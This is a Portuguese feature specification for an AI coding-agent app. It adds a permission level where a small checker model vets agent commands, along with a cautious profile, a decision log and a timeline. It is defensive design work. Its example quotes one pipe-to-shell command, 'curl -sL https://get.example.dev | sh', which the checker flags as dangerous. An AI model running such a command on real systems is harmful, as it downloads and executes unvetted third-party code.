---
id: SPEC-126
status: rascunho
versao: 0.32.0
tipo: recurso
issue: 500
depende-de: [SPEC-118, SPEC-100, SPEC-085]
---

# Conferente e registro das permissões

[Issue #500](https://github.com/mayroncachina/promptorium/issues/500)

## Objetivo

Completa os níveis de permissão da SPEC-118 com o quarto nível, **CHECKED**: um modelo leve, o **conferente**, lê a ação antes de ela rodar. Se achar segura, libera sem incomodar a pessoa; se achar perigosa, chama a pessoa com o parecer. Junto vêm o perfil **Cuidadoso**, o **registro das decisões** e a **timeline** que mostra o que foi liberado, conferido e recusado.

Na SPEC-118, as categorias marcadas com † (instalar dependências, apagar dentro da pasta da sessão, comando sem categoria, rede que executa ou envia) são ASK no Equilibrado. Com esta spec, elas passam a CHECKED, e a pessoa só vê o cartão quando o conferente acha a ação perigosa.

### Exemplo

> A pessoa executa a SPEC-031 · Pagamento com Stripe numa worktree, no modo **Por níveis**, com o perfil Equilibrado.
>
> O agente roda `flutter pub get`, `flutter test` e `dart format`, edita seis arquivos e faz `git commit`. O `flutter pub get` é CHECKED: o conferente responde **seguro** em 1 s e a ação roda com o selo "conferido". O resto é AUTO. A timeline agrupa tudo numa linha discreta ("14 ações liberadas · 1 conferida").
>
> Em seguida, ele roda `curl -sL https://get.example.dev | sh`. A categoria é "rede que executa ou envia", CHECKED. Em 2 s, o conferente responde **perigoso**: "baixa e executa um script de terceiros sem conferir o conteúdo". A sessão passa a "precisa de você", e o cartão mostra o comando, a categoria e o parecer. A pessoa recusa.
>
> Em Permissões › Ver registro, as três decisões aparecem com quem decidiu (regra, conferente ou pessoa).

## Requisitos

### O nível CHECKED e os perfis

- R1 · **Nível CHECKED.** `PermissionLevel` ganha `checked`. As categorias † da SPEC-118 R1 passam a CHECKED no Equilibrado.
- R2 · **Perfis.** Três perfis: **Cuidadoso** (CHECKED vira ASK), **Equilibrado** (o padrão) e **Livre** (CHECKED vira AUTO e ASK vira CHECKED). HUMAN ONLY é igual nos três. Os ajustes por categoria e as regras do app da SPEC-118 continuam valendo.
- R3 · **Decisão.** No `case PermissionRequest()` (`session_manager.dart`), CHECKED chama o conferente e só mostra o cartão se ele achar perigoso. No Claude Code, o hook de níveis não responde no CHECKED, que segue para o app como o ASK.

### Conferente

- R4 · **Execução de conferência.** Uma execução auxiliar estruturada (`runStructured`, SPEC-100), sem ferramentas, com schema próprio. Recebe **só** a ação, a pasta da sessão, a categoria, o motivo que o agente deu e o título da etapa; nunca as mensagens da sessão. Devolve **seguro** ou **perigoso**, uma frase de motivo e o que poderia dar errado. Os valores de segredo do comando vão mascarados (SPEC-085 R8).
- R5 · **Provedor.** Uma linha nova, "Conferente de comandos", em Configurações › Provedores (`ProviderKind.checker`). O padrão é o Claude Code com Haiku e esforço baixo. Em Detalhes, no painel da direita da sessão, a linha "Conferente" soma as conferências ao lado de Tokens acumulados: "9 conferidas · ~14 mil tokens" (D6).
- R6 · **Rápido e com memória.** A mesma ação na mesma sessão reaproveita o parecer (hash do comando normalizado e da pasta). O conferente tem 20 s; se falhar ou passar do tempo, a ação vira ASK, com "Conferente indisponível" no cartão.
- R7 · **Nunca afrouxa sozinho.** O conferente só libera o que já é CHECKED. Ele nunca muda um ASK ou HUMAN ONLY.

### Telas e registro

- R8 · **Permissões.** A seção da SPEC-118 ganha o perfil Cuidadoso, o nível CHECKED na tabela de categorias, e "Provar um comando" passa a dizer quando a ação seria conferida.
- R9 · **Cartão de aprovação.** No CHECKED que o conferente reprovou, o `ApprovalCard` mostra o parecer (motivo e o que poderia dar errado) e não oferece "Sempre permitir neste projeto"; aprovar uma vez continua possível (D5). Com o conferente indisponível, mostra "Conferente indisponível".
- R10 · **Timeline.** Ações AUTO ficam agrupadas numa linha recolhida. CHECKED liberado mostra um selo "conferido". HUMAN ONLY recusado vira um cartão cinza com a regra. Nada disso mostra segredo.
- R11 · **Registro.** Cada decisão fica guardada: sessão, ferramenta, comando mascarado, categoria, nível, quem decidiu (regra, conferente ou pessoa), parecer, tokens e data. Em Permissões, "Ver registro" lista as últimas 200, com filtro por nível. O registro é apagado junto com a sessão.
- R12 · **Fluxos automáticos.** No Autopilot e nas etapas sem a pessoa por perto, um CHECKED reprovado se comporta como o ASK da SPEC-118 R13: pausa só aquela spec e entra em Pedidos.

## Decisões

- D1 · **Conferente próprio do app**, não o modo `auto` do Claude Code nem o modelo da sessão: funciona nos dois provedores, o parecer aparece no cartão e o custo fica pequeno (Haiku, esforço baixo).
- D2 · **Falhou ou demorou, vira ASK.** Nunca libera sem conferência e não trava o agente com uma recusa que ele vai tentar contornar.
- D3 · **O conferente vê pouco.** Só a ação, a pasta, a categoria, o motivo do agente e o título da etapa: menos tokens e menos chance de o texto do agente convencer o conferente.
- D4 · **O perfil Cuidadoso só existe com o CHECKED**, porque é ele que o diferencia do Equilibrado.
- D5 · **Com parecer "perigoso", o cartão não mostra "Sempre permitir neste projeto"**; aprovar uma vez continua possível.
- D6 · **O total do conferente da sessão ("N conferidas · ~X mil tokens") fica em Detalhes**, no painel da direita, ao lado de Tokens acumulados, não na barra de contexto.

## Perguntas em aberto

Nenhuma. As decisões vieram do grill de 09/12/2026, na divisão da SPEC-118.

## Fora do escopo

- Conferir edições de arquivo pelo conteúdo do diff.
- Conferente por projeto ou por categoria (um só, em Provedores).
- Tudo o que a SPEC-118 deixou fora (cofre de credenciais, RBAC, aprovação com prazo, regras nos arquivos do provedor).

## Design

- **Núcleo:** `lib/core/permissions/`:
  - `permission_level.dart`: o `checked` e o perfil Cuidadoso;
  - `command_checker.dart` e `command_checker_schema.dart`: o conferente, o cache e o tempo limite (R4–R7).
- **Provedores:** `lib/core/providers/structured_run.dart`: `ProviderKind.checker` e `AppFlow.checker` (R5).
- **Sessão:** `session_manager.dart` (CHECKED), `widgets/side_panel.dart` (parecer no `ApprovalCard`) e a timeline (R10).
- **Configurações:** `permissions_view.dart` (perfil, nível e "Ver registro").
- **Segredos:** a máscara de `lib/core/secrets/secret_scanner.dart` no registro e na entrada do conferente.
- **Banco:** tabela `PermissionDecisions` (R11). Migração: a próxima versão livre quando for implementada.

## Telas

Canvas validado pelo usuário em 12/12/2026: <https://claude.ai/artifact/AqCZPBgnbfRju9TWXfTJU6> (cópia e PNGs em `docs/mockups/spec-126/`).

1. Cartão de aprovação com o parecer do conferente.
2. Cartão com "Conferente indisponível".
3. Timeline: ações AUTO agrupadas, CHECKED conferido e HUMAN ONLY recusado.
4. Permissões com o perfil Cuidadoso e o nível CHECKED.
5. Registro de decisões.

## Tarefas

- T1 · **Nível e perfis** (R1–R3): `checked`, Cuidadoso, categorias † e a decisão no `session_manager`. Verificar: testes do classificador e da decisão, um por perfil.
- T2 · **Conferente** (R4–R7): execução, schema, cache, tempo limite e a linha em Provedores. Verificar: testes com provedor falso (seguro, perigoso, falha, tempo esgotado).
- T3 · **Telas e registro** (R8–R12): Permissões, cartão, timeline, registro e migração. Verificar: testes de widget e da migração.
- T4 · **Ponta a ponta** no app compilado, com dados isolados, nos dois provedores. Verificar: prints e relatório.

## Critérios de aceite

- [ ] Um comando CHECKED seguro roda sem cartão e com o selo "conferido"; um perigoso mostra o cartão com o parecer, sem "Sempre permitir neste projeto".
- [ ] Com o conferente desligado, falhando ou passando de 20 s, o CHECKED vira ASK, com "Conferente indisponível".
- [ ] O conferente nunca libera um ASK ou HUMAN ONLY.
- [ ] A entrada do conferente não contém mensagens da sessão nem valores de segredo.
- [ ] No Cuidadoso, os CHECKED pedem aprovação; no Livre, os ASK são conferidos.
- [ ] "Ver registro" mostra as decisões com quem decidiu; nenhum segredo aparece no registro nem na timeline.
- [ ] A mesma ação na mesma sessão não chama o conferente duas vezes.
